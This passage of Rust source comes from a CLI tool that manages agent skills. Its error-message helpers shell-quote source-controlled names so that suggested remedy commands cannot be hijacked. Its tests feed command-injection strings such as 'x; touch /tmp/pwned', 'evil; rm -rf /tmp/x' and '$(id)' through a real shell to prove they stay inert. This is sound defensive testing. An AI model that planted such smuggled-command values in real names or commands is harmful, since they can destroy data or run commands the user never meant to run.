/// suggested `mind unmeld ...` ran the injected code.
fn linked_source_gone_message(source_name: &str, path: &str) -> String {
    let quoted = shell_quote(source_name);
    format!(
        "source '{source_name}': linked working tree '{path}' is gone; run `mind unmeld {quoted}` to drop it, or restore the directory"
    )
}

/// The [`MindError::AgentCollision`] message (NS-41). The
/// `mind forget agent:<name>` remedy is a copy-paste command, and `name` is the
/// agent's bare harness name -- its frontmatter `name:` field, source-controlled
/// and not restricted against shell metacharacters (the effective-name safety
/// check in `install.rs` guards only path traversal, not `;`/`'`/`$`/backtick).
/// The whole `agent:<name>` argument is passed through [`shell_quote`] so a
/// name carrying a quote or `$(...)` cannot turn the pasteable remedy into an
/// injection (CLI-225, the same rule as HOOK-106). The earlier `agent '{name}'`
/// and `agents/{name}.md` mentions are prose / a path illustration, not a
/// command, so they are left unquoted.
fn agent_collision_message(name: &str, existing: &str, incoming: &str) -> String {
    let forget_arg = shell_quote(&format!("agent:{name}"));
    format!(
        "agent '{name}' from source '{incoming}' conflicts with the installed agent from \
         '{existing}': both link as agents/{name}.md in the agent home -- \
         run `mind forget {forget_arg}` (or the prefixed name) to remove the existing agent first"
    )
}

/// The [`MindError::SkillCollision`] message (NS-43/NS-45). The
/// `mind meld --namespace <prefix> <repo>` remedy is a copy-paste command
/// (once `<repo>` is filled in), and `suggested` is the prefix derived from the
/// incoming source's repo name / last URL component -- for a local-path meld
/// that is a directory basename, which can carry a `;`/`'`/space and is not
/// restricted against shell metacharacters. It is passed through [`shell_quote`]
/// before it lands in the runnable command (CLI-225, the same rule as
/// HOOK-106). The conflict list built by `format_conflicts` is a bulleted
/// listing, not a command a reader pastes, so its names are not quoted here.
/// The [`MindError::UpgradeRenameCollision`] message (LIFE-46, CLI-225). The
/// `mind forget <key>` remedy is a copy-paste command, and `key` is the
/// colliding manifest key (`kind:name`, the effective name) -- derived from a
/// source-controlled item name. `catalog::is_safe_item_name` rejects only `/`,
/// `\`, a NUL byte, and blocked Unicode; it does NOT restrict shell
/// metacharacters (`;`, whitespace, `$(...)`, a backtick), so `key` is exactly
/// as attacker-influenced as the identities the sibling CLI-225 remedies
/// (`LinkedSourceGone`, `AgentCollision`, `SkillCollision`) already quote. The
/// old message spliced `key` straight into the backticked `mind forget {key}`
/// command: a skill named e.g. `x; touch /tmp/pwned` (or one melded via a
/// curated super-source that pulls in two hostile repos shipping it under a
/// prefix, both dropping their prefix upstream so `mind upgrade` hits the
/// batch-convergence branch that raises this variant) produced a remedy that
/// ran the attacker's command when pasted. `key` is passed through
/// [`shell_quote`] before it lands in the runnable command; the earlier bare
/// `'{key}'` mention at the start of the sentence is prose naming what
/// collided, not a command, so it is left unquoted.
fn upgrade_rename_collision_message(
    key: &str,
    existing_source: &str,
    incoming: &str,
    incoming_source: &str,
) -> String {
    let forget_arg = shell_quote(key);
    format!(
        "upgrade cannot rename to '{key}': it is already claimed by the item from source \
         '{existing_source}', and {incoming} from source '{incoming_source}' would also resolve \
         to this key; run `mind forget {forget_arg}` to remove the item occupying it, or \
         re-namespace the incoming source with `mind meld -N <prefix> <repo>` to avoid the \
         collision"
    )
}

fn skill_collision_message(conflicts: &[(String, String, String)], suggested: &str) -> String {
    let ns = shell_quote(suggested);
    format!(
        "name collision: the following items from the incoming source conflict with \
         already-installed items:\n{}\nrun `mind meld --namespace {ns} <repo>` \
         to namespace the incoming source",
        format_conflicts(conflicts)
    )
}

/// The [`MindError::UnsafePrefix`] message (NS-28/NS-72). `prefix` is
/// source-controlled (a melded repo's `[source].prefix`), so it is routed
/// through [`crate::sanitize::strip_ansi`] before display, the same pattern
/// [`unsafe_name_message`] uses: otherwise the rejection meant to stop a
/// bidi-spoofing or terminal-injecting prefix would itself write that raw
/// payload to stderr. The cause list is worded generically ("an invisible,
/// bidi, or zero-width character") rather than enumerating specific code
/// points, since the exact blocked set lives in `sanitize.rs` and can grow.
fn unsafe_prefix_message(prefix: &str) -> String {
    format!(
        "'{}' cannot be used as a namespace prefix: it must be a single safe path component \
         (no `/`, `\\`, `:`, `.`, `..`, leading `~`, NUL, control character, or an invisible, \
         bidi, or zero-width character)",
        crate::sanitize::strip_ansi(prefix)
    )
}

/// The [`MindError::UnsafeName`] message (NS-28). The raise site
/// (`install.rs`) fires on path-traversal characters, an embedded NUL, and an
/// empty name alike, so the cause list must cover all three rather than only
/// naming path traversal -- otherwise an ordinary-looking name that failed for
/// carrying a NUL (`foo\0bar`, itself stripped for display below) is paired
/// with a cause ("contains path-traversal characters") that plainly does not
/// apply to it. `name` is routed through [`crate::sanitize::strip_ansi`]
/// before display (DSC-95); when that stripping actually changed the value,
/// the message says so explicitly, so the reader is not left comparing the
/// displayed name against what they typed and finding a mismatch with no
/// explanation.
fn unsafe_name_message(name: &str) -> String {
    let stripped = crate::sanitize::strip_ansi(name);
    let display_note = if stripped != name {
        " (shown above with non-printing characters stripped for display)"
    } else {
        ""
    };
    format!(
        "unsafe effective name '{stripped}'{display_note}: contains path-traversal characters, \
         resolves to a relative component (`.`/`..`), contains a NUL byte, or is empty; \
         refusing to build store or link paths from it"
    )
}

/// The [`MindError::ItemNotFound`] message (CLI-179). When `query` itself
/// carries a character DSC-95 would sanitize away for display (a control byte,
/// ANSI escape, or invisible/bidi code point), a plain "no item matches"
/// leaves the reader stuck comparing a name they can see (from `recall`,
/// already sanitized for display) against a ref they typed that will never
/// literally match it; a trailing hint names the likely cause instead of
/// leaving the mismatch unexplained.
fn item_not_found_message(query: &str, sources: usize) -> String {
    let base = if sources == 0 {
        format!(
            "no item matches '{query}'; no sources are melded yet -- run `mind meld <repo>` to add one"
        )
    } else {
        format!(
            "no item matches '{query}' across {sources} melded source(s); run `mind probe` to search available items"
        )
    };
    if crate::sanitize::has_blocked_chars(query) {
        format!(
            "{base} (note: this ref may contain a non-printing character that makes it \
             untypeable as shown; compare it byte-for-byte with `mind probe`)"
        )
    } else {
        base
    }
}

/// The [`MindError::NotInstalled`] message. DSC-95 sanitizes the *display* of
/// an installed name (e.g. in `recall`) while keeping the raw name as
/// identity, so `forget <the displayed name>` can fail here even though
/// `recall` just showed what looks like the same name -- because the raw name
/// carries a non-printing character `recall`'s display stripped. A trailing
/// hint names that possibility rather than leaving an unfalsifiable-looking
/// contradiction.
fn not_installed_message(name: &str) -> String {
    if crate::sanitize::has_blocked_chars(name) {
        format!(
            "'{name}' is not installed (note: this ref may contain a non-printing character \
             that makes it untypeable as shown; compare it byte-for-byte with `mind recall`)"
        )
    } else {
        format!("'{name}' is not installed")
    }
}

/// The [`MindError::InvalidRoot`] message (DSC-95). Both `source_name` and
/// `root` are source-controlled and reach `main.rs`'s `eprintln!("error:
/// {err}")` verbatim, so each is routed through [`crate::sanitize::strip_ansi`]
/// before display -- the same pattern [`unsafe_name_message`] uses.
fn invalid_root_message(source_name: &str, root: &str) -> String {
    format!(
        "source '{}': scan root '{}' is not a directory in the clone",
        crate::sanitize::strip_ansi(source_name),
        crate::sanitize::strip_ansi(root)
    )
}

/// The [`MindError::LinkKindMismatch`] message (LNK-21). `kind` is usually one
/// of the five item-kind words ("agent" is the one that needs "an"), but for
/// the frontmatter-parse-failure call site it is arbitrary source-controlled
/// text, so this picks the article rather than hardcoding "a".
fn link_kind_mismatch_message(source_name: &str, path: &str, kind: &str, reason: &str) -> String {
    let article = if kind.starts_with(['a', 'e', 'i', 'o', 'u']) {
        "an"
    } else {
        "a"
    };
    format!(
        "source '{}': linked path '{}' cannot be {article} {}: {}",
        crate::sanitize::strip_ansi(source_name),
        crate::sanitize::strip_ansi(path),
        crate::sanitize::strip_ansi(kind),
        crate::sanitize::strip_ansi(reason)
    )
}

/// The [`MindError::DuplicateItem`] message (DSC-95). Both `source_name` and
/// `name` are source-controlled and reach `main.rs`'s `eprintln!("error:
/// {err}")` verbatim, so each is routed through [`crate::sanitize::strip_ansi`]
/// before display -- the same pattern [`unsafe_name_message`] uses.
fn duplicate_item_message(source_name: &str, kind: ItemKind, name: &str) -> String {
    format!(
        "source '{}': {kind} '{}' appears under more than one scan root; roots must not yield \
         the same item",
        crate::sanitize::strip_ansi(source_name),
        crate::sanitize::strip_ansi(name)
    )
}

/// The [`MindError::LearnPatternNoMatch`] message (CLI-236, CLI-225, DSC-95).
/// See the variant's doc comment for why `source_name` is both sanitized and,
/// for the occurrence inside the backticked `mind probe` command, shell-quoted:
/// it is source-controlled (an item-link identity embeds a repo-controlled
/// path) and this message is its own suggested remedy, so an unquoted
/// occurrence would let a hostile repo turn the remedy into an injection when
/// pasted, exactly the class of bug `hooks_not_run_message` closed for HOOK-106
/// and generalized here as CLI-225. `pattern` never appears inside a command
/// here, but is sanitized too, defensively.
fn learn_no_match_message(pattern: &str, source_name: &str) -> String {
    let pattern = crate::sanitize::strip_ansi(pattern);
    let source_name = crate::sanitize::strip_ansi(source_name);
    let quoted = shell_quote(&source_name);
    format!(
        "--learn pattern '{pattern}' matches no item in source '{source_name}'; run `mind probe --source {quoted} --no-tui` to list what it offers. An item the source's inventory does not declare needs `--add-root <dir>` at the meld that registers the source (`unmeld` first if it is already melded), and a curated super-source's nested sources register as their own sources"
    )
}

/// The [`MindError::ProfileNotFound`] message (PROF-14, DSC-95). The profile
/// and declared names are sanitized too, defensively: a declared name has
/// passed PROF-2, but the queried one may come from a curator entry.
fn profile_not_found_message(profile: &str, source_name: &str, declared: &[String]) -> String {
    let profile = crate::sanitize::strip_ansi(profile);
    let source_name = crate::sanitize::strip_ansi(source_name);
    if declared.is_empty() {
        format!("source '{source_name}' declares no profiles, so it has no profile '{profile}'")
    } else {
        let names: Vec<String> = declared
            .iter()
            .map(|d| crate::sanitize::strip_ansi(d))
            .collect();
        format!(
            "source '{source_name}' declares no profile '{profile}'; declared profiles: {}",
            names.join(", ")
        )
    }
}

fn status_suffix(status: Option<ExitStatus>) -> String {
    match status.and_then(|s| s.code()) {
        Some(code) => format!(" (exit {code})"),
        None => String::new(),
    }
}

impl MindError {
    /// Build an [`MindError::Io`] tagged with the path it happened at.
    pub fn io(path: impl Into<PathBuf>, source: std::io::Error) -> Self {
        MindError::Io {
            path: path.into(),
            source,
        }
    }

    /// Build an [`MindError::Json`] tagged with what was being processed.
    pub fn json(what: impl Into<String>, source: serde_json::Error) -> Self {
        MindError::Json {
            what: what.into(),
            source,
        }
    }

    /// The process exit code for this error (CLI-175, CLI-255): 3 for a hook
    /// that failed, 130 for a hook interrupted by Ctrl-C (the shell convention
    /// for SIGINT), and 1 for everything else.
    // spec: CLI-175 CLI-255
    pub fn exit_code(&self) -> u8 {
        match self {
            MindError::HookFailed { .. } => 3,
            MindError::HookInterrupted { .. } => 130,
            _ => 1,
        }
    }

    /// Whether this is an I/O failure because the path cannot be written
    /// (permission denied, a read-only filesystem): a sandbox denying writes
    /// to a lobe (LOBE-6).
    pub fn is_unwritable(&self) -> bool {
        match self {
            MindError::Io { source, .. } => matches!(
                source.kind(),
                std::io::ErrorKind::PermissionDenied | std::io::ErrorKind::ReadOnlyFilesystem
            ),
            _ => false,
        }
    }

    /// Whether this error is a hook stopping the run (HOOK-30, HOOK-21,
    /// HOOK-171): a failure, an abort, or a Ctrl-C. A loop that skips a
    /// failing entry and carries on must pass these through instead, so the
    /// run stops with the hook's error and exit code (CLI-255).
    // spec: HOOK-172
    pub fn is_hook_stop(&self) -> bool {
        matches!(
            self,
            MindError::HookFailed { .. }
                | MindError::HookAborted { .. }
                | MindError::HookInterrupted { .. }
        )
    }

    /// A stable kebab-case slug that identifies this error variant. Used as the
    /// `kind` field in the JSON error envelope emitted under `--json` (CLI-181).
    /// These slugs are API: they must not change once assigned.
    // spec: CLI-182
    pub fn kind(&self) -> &'static str {
        match self {
            MindError::HomeDirNotFound => "home-dir-not-found",
            MindError::Io { .. } => "io",
            MindError::Json { .. } => "json",
            MindError::Toml { .. } => "toml",
            MindError::ConfigToml { .. } => "config-toml",
            MindError::TomlWrite { .. } => "toml-write",
            MindError::UnknownLobe { .. } => "unknown-lobe",
            MindError::UnknownKind { .. } => "unknown-kind",
            MindError::UnknownPreset { .. } => "unknown-preset",
            MindError::HomeNotAllowed { .. } => "home-not-allowed",
            MindError::LobeNotAllowed { .. } => "lobe-not-allowed",
            MindError::SourceInOtherHome { .. } => "source-in-other-home",
            MindError::MoveNeedsBuild { .. } => "move-needs-build",
            MindError::LobeTargetRequired => "lobe-target-required",
            MindError::BrokenSymlinkPath { .. } => "broken-symlink-path",
            MindError::MindToml { .. } => "mind-toml",
            MindError::Manifest { .. } => "manifest",
            MindError::MetadataTooLarge { .. } => "metadata-too-large",
            MindError::BadMetadataSize { .. } => "bad-metadata-size",
            MindError::InvalidRepoSpec { .. } => "invalid-repo-spec",
            MindError::UnsafeRepoSpec { .. } => "unsafe-repo-spec",
            MindError::UnsupportedRepoScheme { .. } => "unsupported-repo-scheme",
            MindError::BadItemLink { .. } => "bad-item-link",
            MindError::InvalidItemRef { .. } => "invalid-item-ref",
            MindError::ReservedPrefix { .. } => "reserved-prefix",
            MindError::MeldedSourceReservedPrefix { .. } => "melded-source-reserved-prefix",
            MindError::UnsafePrefix { .. } => "unsafe-prefix",
            MindError::NamespaceLocked { .. } => "namespace-locked",
            MindError::SourceExists { .. } => "source-exists",
            MindError::SourceNotFound { .. } => "source-not-found",
            MindError::NotAnAdoptCandidate { .. } => "not-an-adopt-candidate",
            MindError::InvalidPattern { .. } => "invalid-pattern",
            MindError::AmbiguousSource { .. } => "ambiguous-source",
            MindError::ItemNotFound { .. } => "item-not-found",
            MindError::AmbiguousItem { .. } => "ambiguous-item",
            MindError::UpgradeRenameCollision { .. } => "upgrade-rename-collision",
            MindError::NotInstalled { .. } => "not-installed",
            MindError::SyncFailed { .. } => "sync-failed",
            MindError::IncompatibleVersion { .. } => "incompatible-version",
            MindError::MindTomlTooNew { .. } => "mind-toml-too-new",
            MindError::LinkOccupied { .. } => "link-occupied",
            MindError::BadReference { .. } => "bad-reference",
            MindError::Git { .. } => "git",
            MindError::CuratorAllNestedFailed { .. } => "curator-all-nested-failed",
            MindError::GitNotFound => "git-not-found",
            MindError::ConflictingPin { .. } => "conflicting-pin",
            MindError::BadPinSpec { .. } => "bad-pin-spec",
            MindError::BadAutoUpdate { .. } => "bad-auto-update",
            MindError::AutoUpdateForbidden => "auto-update-forbidden",
            MindError::BadDuration { .. } => "bad-duration",
            MindError::SettingsJson { .. } => "settings-json",
            MindError::NoMatchingRelease { .. } => "no-matching-release",
            MindError::InvalidRoot { .. } => "invalid-root",
            MindError::LinkNotASkill { .. } => "link-not-a-skill",
            MindError::BadKindFlag { .. } => "bad-kind-flag",
            MindError::LinkNotAFile { .. } => "link-not-a-file",
            MindError::LinkKindNotSupported { .. } => "link-kind-not-supported",
            MindError::LinkNotLinkableFile { .. } => "link-not-linkable-file",
            MindError::LinkKindUnresolved { .. } => "link-kind-unresolved",
            MindError::LinkKindMismatch { .. } => "link-kind-mismatch",
            MindError::LinkRefUnsatisfiable { .. } => "link-ref-unsatisfiable",
            MindError::BadIgnorePattern { .. } => "bad-ignore-pattern",
            MindError::IgnoresOwnAnchor { .. } => "ignores-own-anchor",
            MindError::ExpandsIgnoredFile { .. } => "expands-ignored-file",
            MindError::InvalidLearnPattern { .. } => "invalid-learn-pattern",
            MindError::LearnPatternNoMatch { .. } => "learn-pattern-no-match",
            MindError::InvalidProfileName { .. } => "invalid-profile-name",
            MindError::ProfileNotFound { .. } => "profile-not-found",
            MindError::ProfileFlagOnItemLink { .. } => "profile-flag-on-item-link",
            MindError::DuplicateItem { .. } => "duplicate-item",
            MindError::ReviewFailed { .. } => "review-failed",
            MindError::SourceNotAllowed { .. } => "source-not-allowed",
            MindError::LocalMeldForbidden { .. } => "local-meld-forbidden",
            MindError::InsecureTransportForbidden { .. } => "insecure-transport-forbidden",
            MindError::UnpinnedSourceForbidden { .. } => "unpinned-source-forbidden",
            MindError::InvalidPolicy { .. } => "invalid-policy",
            MindError::LobesLocked { .. } => "lobes-locked",
            MindError::HookFailed { .. } => "hook-failed",
            MindError::UnsupportedPlatform { .. } => "unsupported-platform",
            MindError::DownloadFailed { .. } => "download-failed",
            MindError::SelfUpdateRefused { .. } => "self-update-refused",
            MindError::ReleaseAssetEmpty => "release-asset-empty",
            MindError::TargetNotWritable { .. } => "target-not-writable",
            MindError::NotADirectory { .. } => "not-a-directory",
            MindError::ConfirmationRequired { .. } => "confirmation-required",
            MindError::DestinationNotRepo { .. } => "destination-not-repo",
            MindError::NestedInHook => "nested-in-hook",
            MindError::InvalidRef { .. } => "invalid-ref",
            MindError::AbsorbCollision { .. } => "absorb-collision",
            MindError::AgentCollision { .. } => "agent-collision",
            MindError::SkillCollision { .. } => "skill-collision",
            MindError::UnsafeName { .. } => "unsafe-name",
            MindError::DigestMismatch { .. } => "digest-mismatch",
            MindError::SignatureVerificationFailed { .. } => "signature-verification-failed",
            MindError::SelfUpdatePolicy { .. } => "self-update-policy",
            MindError::HomebrewManaged { .. } => "homebrew-managed",
            MindError::SelfUpdateInvalidTarget { .. } => "self-update-invalid-target",
            MindError::StateTooNew { .. } => "state-too-new",
            MindError::ManifestJournal { .. } => "manifest-journal",
            MindError::RecoveryPending { .. } => "recovery-pending",
            MindError::TransactionJournal { .. } => "transaction-journal",
            MindError::BuildEventRequiresItemTarget => "build-event-requires-item-target",
            MindError::ItemsEventRequiresSourceTarget => "items-event-requires-source-target",
            MindError::HookAborted { .. } => "hook-aborted",
            MindError::HookInterrupted { .. } => "hook-interrupted",
            MindError::BadHistorySince { .. } => "bad-history-since",
            MindError::LobeBaseMissing { .. } => "lobe-base-missing",
            MindError::UnsafeClonePath { .. } => "unsafe-clone-path",
            MindError::AmbiguousHookTarget { .. } => "ambiguous-hook-target",
            MindError::LinkedSourceGone { .. } => "linked-source-gone",
            MindError::HooksNotRun { .. } => "hooks-not-run",
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::process::Command;

    /// NS-25/NS-26: the kind wording in the two errors is built from
    /// `ItemKind::ALL`, and `ALL` covers every variant.
    #[test]
    fn kind_word_lists_cover_every_kind() {
        // spec: NS-25 NS-26
        let invalid = MindError::InvalidItemRef { name: "x".into() }.to_string();
        let reserved = MindError::ReservedPrefix { prefix: "x".into() }.to_string();
        for k in ItemKind::ALL {
            let w = k.as_str();
            assert_eq!(ItemKind::parse(w), Some(k), "ALL round-trips through parse");
            assert!(invalid.contains(&format!("'{w}:name'")), "{invalid}");
            assert!(reserved.contains(w), "{reserved}");
        }
        assert_eq!(
            ItemKind::word_list(),
            "skill, agent, rule, command, workflow, tool, resource"
        );
        // An exhaustive match: adding a variant breaks the build here until
        // ALL (and this test) are updated.
        for k in ItemKind::ALL {
            match k {
                ItemKind::Skill
                | ItemKind::Agent
                | ItemKind::Rule
                | ItemKind::Command
                | ItemKind::Workflow
                | ItemKind::Tool
                | ItemKind::Resource => {}
            }
        }
        assert_eq!(ItemKind::ALL.len(), 7);
    }

    /// LNK-20/WF-6: the two link-refusal messages carry the remedy and the
    /// corrected link-form wording.
    #[test]
    fn link_refusal_messages_carry_the_remedy() {
        // spec: LNK-20 WF-6
        let wf = MindError::LinkKindNotSupported {
            source_name: "s".into(),
            path: "workflows/x.js".into(),
        }
        .to_string();
        for needle in [
            "mind probe <name>",
            "mind learn <ref>",
            "--add-root",
            "a blob link takes a .md file, a tree link takes a skill directory",
        ] {
            assert!(wf.contains(needle), "{needle}: {wf}");
        }
        let js = MindError::LinkNotLinkableFile {
            source_name: "s".into(),
            path: "x.js".into(),
        }
        .to_string();
        assert!(js.contains("meld the repo instead"), "{js}");
        assert!(js.contains("JavaScript file"), "{js}");
        assert!(!js.contains("names a workflow"), "{js}");
        let reserved = MindError::ReservedPrefix { prefix: "p".into() }.to_string();
        assert!(reserved.contains("future kind"), "{reserved}");
        assert!(
            MindError::InvalidItemRef { name: "x".into() }
                .to_string()
                .contains("or 'owner/repo#name')")
        );
    }

    /// `command` is a full item kind: it parses, names itself, maps to the
    /// `commands/` directory both ways, and is linked into agent homes.
    #[test]
    fn command_is_a_linked_item_kind() {
        // spec: CMD-1 CMD-4
        assert_eq!(ItemKind::parse("command"), Some(ItemKind::Command));
        assert_eq!(ItemKind::Command.as_str(), "command");
        assert_eq!(ItemKind::Command.dir(), "commands");
        assert_eq!(ItemKind::from_dir("commands"), Some(ItemKind::Command));
        assert!(
            ItemKind::LINKABLE.contains(&ItemKind::Command),
            "a command is discovered by the harness, so it links into agent homes"
        );
        assert!(
            !ItemKind::LINKABLE.contains(&ItemKind::Tool),
            "a tool stays store-only (TOOL-3)"
        );
        // The kinds filter a lobe may carry accepts it by name (HARN-1).
        assert_eq!(
            ItemKind::parse_kinds(&["command".to_string()]).unwrap(),
            vec![ItemKind::Command]
        );
    }

    /// `workflow` is a full item kind on the same terms: it parses, names
    /// itself, maps to the `workflows/` directory both ways, and is linked into
    /// agent homes (the harness discovers it, unlike a tool).
    #[test]
    fn workflow_is_a_linked_item_kind() {
        // spec: WF-1 WF-6
        assert_eq!(ItemKind::parse("workflow"), Some(ItemKind::Workflow));
        assert_eq!(ItemKind::Workflow.as_str(), "workflow");
        assert_eq!(ItemKind::Workflow.dir(), "workflows");
        assert_eq!(ItemKind::from_dir("workflows"), Some(ItemKind::Workflow));
        assert!(
            ItemKind::LINKABLE.contains(&ItemKind::Workflow),
            "the harness reads workflows out of the agent home, so the kind links"
        );
        // The kinds filter a lobe may carry accepts it by name (HARN-1, WF-12).
        assert_eq!(
            ItemKind::parse_kinds(&["workflow".to_string()]).unwrap(),
            vec![ItemKind::Workflow]
        );
        // The serialized form round-trips, so a persisted `item_kind` (STO-81)
        // reads back as the same kind.
        let json = serde_json::to_string(&ItemKind::Workflow).unwrap();
        assert_eq!(json, "\"workflow\"");
        assert_eq!(
            serde_json::from_str::<ItemKind>(&json).unwrap(),
            ItemKind::Workflow
        );
    }

    /// `shell_quote` round-trips a malicious identity through a real `sh -c`
    /// invocation byte-for-byte (HOOK-106): the same technique `hook.rs::run_hook`
    /// uses to run declared hooks, applied here in the other direction to prove
    /// the quoting is what actually protects the pasteable remedy. A source
    /// name, marketplace alias, or item-link path segment is not restricted
    /// against shell metacharacters (`validate_prefix`/`is_safe_manifest_path`
    /// allow them), so an identity carrying `;`, `$(...)`, a backtick, and an
    /// embedded single quote must survive quoting unexecuted and unexpanded.
    /// Interpolating the same identity BARE (no quoting) would instead run the
    /// injected `touch`/`echo`/backtick commands, which is exactly the defect
    /// this test would catch on the unfixed code.
    #[test]
    fn shell_quote_round_trips_a_malicious_identity_through_a_real_shell() {
        // spec: HOOK-106
        if Command::new("sh").arg("-c").arg("true").status().is_err() {
            // No `sh` on PATH in this environment (mirrors selfupdate.rs's
            // `have("sh")` skip): nothing to prove here, so skip rather than
            // fail on an environment gap unrelated to the fix.
            return;
        }
        let evil = "x; touch /tmp/mind-hook-106-pwned; echo $(id) `whoami` it's-evil";
        let quoted = shell_quote(evil);

        // The quoted form must never contain the same run of characters that
        // would let a shell parse it as anything other than one literal
        // argument: no closing quote leaves an unquoted `;`/`$(`/backtick
        // stretch reachable.
        let output = Command::new("sh")
            .arg("-c")
            .arg(format!("printf '%s' {quoted}"))
            .output()
            .expect("sh -c must run");
        assert!(
            output.status.success(),
            "the quoted identity must parse as a single shell argument: {quoted:?}\nstderr: {}",
            String::from_utf8_lossy(&output.stderr)
        );
        assert_eq!(
            String::from_utf8_lossy(&output.stdout),
            evil,
            "the shell must see the identity back EXACTLY as given, proving none of \
             ';', '$(...)', backtick, or the embedded quote were interpreted rather \
             than passed through literally: quoted form was {quoted:?}"
        );

        // Belt-and-braces: the injected commands must not have actually run.
        let sentinel = std::path::Path::new("/tmp/mind-hook-106-pwned");
        assert!(
            !sentinel.exists(),
            "the embedded 'touch' must not have executed"
        );
        let _ = std::fs::remove_file(sentinel);
    }

    /// P2 boundary coverage: every awkward identity a source name could carry
    /// must survive `shell_quote` as one literal argument through a real shell --
    /// a lone single quote, a trailing backslash, an embedded newline, and the
    /// characters a DOUBLE-quoted frame would NOT neutralize on its own (`"`,
    /// `$`, and a backtick command substitution). `shell_quote` single-quotes,
    /// so all of these are inert; this proves it directly rather than by
    /// inspection. If any escaped through, the injected `touch` would drop the
    /// per-case sentinel.
    #[test]
    fn shell_quote_neutralizes_every_boundary_identity_through_a_real_shell() {
        // spec: HOOK-106
        if Command::new("sh").arg("-c").arg("true").status().is_err() {
            return;
        }
        // Each payload embeds a `touch <sentinel>` attempt via a different
        // metacharacter class; none may fire once quoted.
        let cases = [
            ("lone-quote", "'", "'"),
            ("trailing-backslash", r"github.com/a/b\", r"github.com/a/b\"),
            (
                "newline",
                "a\ntouch /tmp/mind-hq-nl\nb",
                "a\ntouch /tmp/mind-hq-nl\nb",
            ),
            (
                "double-quote",
                "a\"; touch /tmp/mind-hq-dq; \"b",
                "a\"; touch /tmp/mind-hq-dq; \"b",
            ),
            (
                "dollar-paren",
                "$(touch /tmp/mind-hq-dp)",
                "$(touch /tmp/mind-hq-dp)",
            ),
            (
                "backtick",
                "`touch /tmp/mind-hq-bt`",
                "`touch /tmp/mind-hq-bt`",
            ),
        ];
        for (name, payload, expected) in cases {
            let quoted = shell_quote(payload);
            // Run through a real shell as the sole argument to `printf %s`.
            let out = Command::new("sh")
                .arg("-c")
                .arg(format!("printf '%s' {quoted}"))
                .output()
                .unwrap_or_else(|e| panic!("[{name}] sh failed: {e}"));
            assert!(
                out.status.success(),
                "[{name}] quoted form must parse as one argument: {quoted:?} stderr {}",
                String::from_utf8_lossy(&out.stderr)
            );
            assert_eq!(
                String::from_utf8_lossy(&out.stdout),
                expected,
                "[{name}] the shell must return the identity literally: quoted {quoted:?}"
            );
        }
        // None of the substitution/newline payloads may have executed `touch`.
        for p in [
            "/tmp/mind-hq-nl",
            "/tmp/mind-hq-dq",
            "/tmp/mind-hq-dp",
            "/tmp/mind-hq-bt",
        ] {
            let path = std::path::Path::new(p);
            let existed = path.exists();
            let _ = std::fs::remove_file(path);
            assert!(!existed, "an injected touch executed and dropped {p}");
        }
    }

    /// A plain identity (no shell metacharacters) round-trips unchanged in
    /// substance -- `shell_quote` is applied unconditionally, so this pins that
    /// doing so is harmless for the common case.
    #[test]
    fn shell_quote_is_harmless_for_a_plain_identity() {
        // spec: HOOK-106
        assert_eq!(
            shell_quote("github.com/jaemk/agents"),
            "'github.com/jaemk/agents'"
        );
    }

    /// `shell_quote` closes, escapes, and reopens an embedded single quote with
    /// the POSIX `'\''` idiom.
    #[test]
    fn shell_quote_escapes_embedded_single_quotes() {
        // spec: HOOK-106
        assert_eq!(shell_quote("it's"), r"'it'\''s'");
    }

    /// The `HooksNotRun` single-identity remedy (HOOK-106) quotes the resolved
    /// identity rather than interpolating it bare: a source/item identity
    /// carrying shell metacharacters must not appear unquoted in the printed
    /// "re-run with ..." command. Fails against the unfixed
    /// `format!("... {one} ...")` interpolation, which would place the raw
    /// `;`/`$(...)`/backtick text straight into the message.
    #[test]
    fn hooks_not_run_message_shell_quotes_the_single_resolved_identity() {
        // spec: HOOK-106
        let evil = "evil; rm -rf /tmp/x".to_string();
        let msg =
            hooks_not_run_message("target-as-typed", "install", 1, std::slice::from_ref(&evil));
        assert!(
            msg.contains(&shell_quote(&evil)),
            "the remedy must carry the shell-quoted identity: {msg}"
        );
        assert!(
            !msg.contains("run evil; rm -rf /tmp/x --event"),
            "the remedy must never place the identity bare (unquoted) into the \
             runnable command: {msg}"
        );
    }

    /// The multi-identity remedy (HOOK-106/107) quotes every resolved identity
    /// in its parenthetical list, not just the first. `c` carries an embedded
    /// single quote (unlike `a`/`b`, which have no metacharacter `shell_quote`
    /// would actually need to escape) so that `shell_quote(c)` and a naive bare
    /// `'{c}'` interpolation produce DIFFERENT text: without this case, `a` and
    /// `b` alone would pass against the unfixed bare `'{n}'` interpolation too,
    /// since quoting a value with no embedded quote is a no-op either way.
    #[test]
    fn hooks_not_run_message_shell_quotes_every_resolved_identity_in_the_list() {
        // spec: HOOK-106 HOOK-107
        let a = "one; touch /tmp/a".to_string();
        let b = "two`whoami`".to_string();
        let c = "x'; rm -rf ~; echo '".to_string();
        let msg = hooks_not_run_message("glob*", "install", 3, &[a.clone(), b.clone(), c.clone()]);
        assert!(msg.contains(&shell_quote(&a)), "{msg}");
        assert!(msg.contains(&shell_quote(&b)), "{msg}");
        assert!(msg.contains(&shell_quote(&c)), "{msg}");
        assert!(!msg.contains("(one; touch /tmp/a"), "{msg}");
        // `shell_quote(c)` closes/escapes/reopens the embedded quote with the
        // `'\''` idiom; a bare `'{c}'` interpolation would instead close the
        // frame early at `c`'s first `'`, leaving `; rm -rf ~; echo ''`
        // reachable as unquoted shell text.
        assert!(
            !msg.contains("'x'; rm -rf ~; echo ''"),
            "must never carry the broken bare `'{{n}}'` interpolation of the \
             single-quote-carrying identity: {msg}"
        );
    }

    /// HOOK-106/107/108: an incoherent "0 matched target(s)" remedy never
    /// renders -- `hooks_not_run_message` is only ever reached with a non-empty
    /// `resolved` (both `run_source_hooks` and `run_item_hooks` build
    /// `MindError::HooksNotRun` only after at least one contributor pushed a
    /// resolved identity), and this pins the invariant with a `debug_assert`
    /// so a future construction site that violates it fails loudly in
    /// debug/test builds rather than emitting self-contradictory text.
    #[test]
    #[should_panic(expected = "resolved must never be empty")]
    fn hooks_not_run_message_asserts_resolved_is_never_empty() {
        // spec: HOOK-106
        let _ = hooks_not_run_message("target", "install", 0, &[]);
    }

    /// CLI-225: `LearnPatternNoMatch`'s remedy is its own suggested `mind probe`
    /// command, and the source identity it carries is source-controlled: an
    /// item-link identity is `host/owner/repo#<item_path>`, and `item_path` is
    /// validated only against traversal, not shell metacharacters, so a
    /// hostile repo can make this exact identity the source name (e.g. by
